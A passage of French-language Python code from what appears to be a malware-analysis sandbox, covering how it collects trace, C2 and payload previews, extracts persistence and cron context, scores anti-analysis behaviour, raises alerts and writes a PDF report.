        f = str(r.get("fichier") or "")
        if re.fullmatch(r"relances/[0-9]{1,3}\.txt", f):
            cand.append((f, _lire_borne(dossier / f)))
    cand.append(("strace.txt", _lire_borne(dossier / "strace.txt")))
    try:
        c2 = sorted(n for n in os.listdir(dossier / "c2") if _RE_C2.fullmatch(n))
    except OSError:
        c2 = []
    cand += [(f"c2/{n}", _lire_borne(dossier / "c2" / n)) for n in c2]
    for c in rapport.get("catalogue") or []:
        n = str(c.get("nom") or "")
        if MOTIF_CATALOGUE.fullmatch(n):
            cand.append((f"catalogue/{n}", _lire_borne(dossier / "catalogue" / n)))
    out, vus = [], set()
    for ch, b in cand:
        if b is None or ch in vus:
            continue
        vus.add(ch)
        a = ap.apercu(ch, b)
        if ch in charges_txt:
            a["genre"] = "charge_texte"
        out.append(a)
        if len(out) >= APERCUS_MAX:
            break
    return out


def _contextes(dossier: Path, rapport: dict, elfs: dict) -> None:
    """rapport["extraits"], ["cron"], ["persistance_contexte"] (#4631) : textes.zip déchiffré en mémoire seulement."""
    clairs = _textes_clairs(dossier)
    textes = {str(t.get("chemin")): clairs[t["entree"]] for t in rapport.get("textes") or []
              if isinstance(t, dict) and t.get("entree") in clairs}
    contenus = dict(textes)
    contenus.update(elfs)
    par_sha = {hashlib.sha256(b).hexdigest(): b for b in contenus.values()}
    fichiers = [f for f in (rapport.get("persistance") or []) + (rapport.get("fichiers") or []) if isinstance(f, dict)]
    deposes = {str(f.get("chemin")) for f in fichiers}
    rapport["extraits"] = ex.extraits(fichiers, contenus, par_sha)
    rapport["cron"] = ex.cron(textes, deposes)
    rapport["persistance_contexte"] = ex.persistance([p for p in rapport.get("persistance") or [] if isinstance(p, dict)],
                                                     fichiers, rapport["cron"], textes)


def anti_analyse(dossier: Path, rapport: dict) -> dict | None:
    """Score anti-analyse lu dans un .bot_debug.log relevé (textes.zip), s'il existe."""
    textes = None
    for t in rapport.get("textes") or []:
        if isinstance(t, dict) and str(t.get("chemin") or "").endswith(".bot_debug.log"):
            textes = textes if textes is not None else _textes_clairs(dossier)
            b = textes.get(t.get("entree"))
            if b:
                score, criteres = al.score_antianalyse(b[:65536].decode("utf-8", "replace"))
                if score is not None:
                    return {"fichier": t["chemin"], "score": score, "criteres": criteres[:16]}
    return None


def _completer(dossier: Path, rapport: dict, elfs: dict) -> None:
    """0.10.0 : score anti-analyse, aperçus et alerte ; aucun échec ne remonte au passage."""
    for cle, f in (("anti_analyse", lambda: anti_analyse(dossier, rapport)),
                   ("apercus", lambda: apercus(dossier, rapport, elfs))):
        try:
            v = f()
            if v is not None:
                rapport[cle] = v
        except Exception as e:  # noqa: BLE001
            rapport[cle + "_erreur"] = type(e).__name__
    try:
        a = al.noter(dossier.parent.parent / "alertes.jsonl", rapport, rapport.get("fin") or "")
        if a:
            rapport["alerte"] = a
            audit("sas_banc_alerte", rapport["id"], a["niveau"])
    except Exception as e:  # noqa: BLE001
        rapport["alerte_erreur"] = type(e).__name__
        audit("sas_banc_alerte", rapport["id"], "erreur_" + re.sub(r"[^a-z_]", "", type(e).__name__.lower())[:30])


def _rapport_pdf(dossier: Path, rapport: dict) -> bool:
    """rapport.pdf du passage ; échec ⇒ rapport["pdf_erreur"] (rend True : rapport.json à réécrire)."""
    try:
        from . import rapport as rp
        from . import rapport_pdf
        archive = sorted({n for n, p in rp.pieces(dossier, rapport)
                          if p.exists()} | {"rapport.pdf"})
        traces = {}
        for nom in ["strace.txt"] + [str(x.get("fichier")) for x in rapport.get("relances") or []
                                     if isinstance(x, dict) and re.fullmatch(r"relances/[0-9]{1,3}\.txt",
                                                                             str(x.get("fichier")))][:2]:
            b = _lire_borne(dossier / nom, 1 << 20)
            if b:
                traces[nom] = b.decode("utf-8", "replace")
        _ecrire_atomique_octets(dossier / "rapport.pdf", rapport_pdf.generer(rapport, archive, traces))
        return False
    except Exception as e:  # noqa: BLE001 — le PDF ne fait jamais échouer le passage
        rapport["pdf_erreur"] = type(e).__name__
        return True


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(prog="sbx-banc-passer", description="Passe UN échantillon dans un clone éphémère.")
    ap.add_argument("echantillon", type=Path, nargs="?")
    ap.add_argument("--duree", type=int, default=DUREE_DEFAUT)
    ap.add_argument("--catalogue", type=Path, help="charges déjà collectées, remises si le relais échoue")
    ap.add_argument("--session", type=Path, help="session JSONL du sas telnet à rejouer (au lieu d'un échantillon)")
    a = ap.parse_args(argv)

    def _terme(signum, _frame):  # SIGTERM/SIGHUP : lever pour passer par le finally (clone détruit, id effacé)
        raise SystemExit(128 + signum)

    signal.signal(signal.SIGTERM, _terme)
    signal.signal(signal.SIGHUP, _terme)
    try:
        if (a.echantillon is None) == (a.session is None):
            print("refus : un échantillon OU --session", file=sys.stderr)
            return 2
        dossier = passer(a.echantillon, a.duree, catalogue=a.catalogue, session=a.session)
    except rj.SessionInvalide as e:
        print(f"refus : {e}", file=sys.stderr)
        return 1
    except ValueError as e:
        print(f"refus : {e}", file=sys.stderr)
        return 2
    except ErreurBanc as e:
        print(f"refus : {e.raison}", file=sys.stderr)
        return 3 if e.raison == "arch_inconnue" else 1
    except OSError as e:
        print(f"refus : {e.strerror}", file=sys.stderr)
        return 1
    print(dossier / "rapport.json")
    rapport = json.loads((dossier / "rapport.json").read_text())
    return 0 if rapport["erreur"] is None else 1
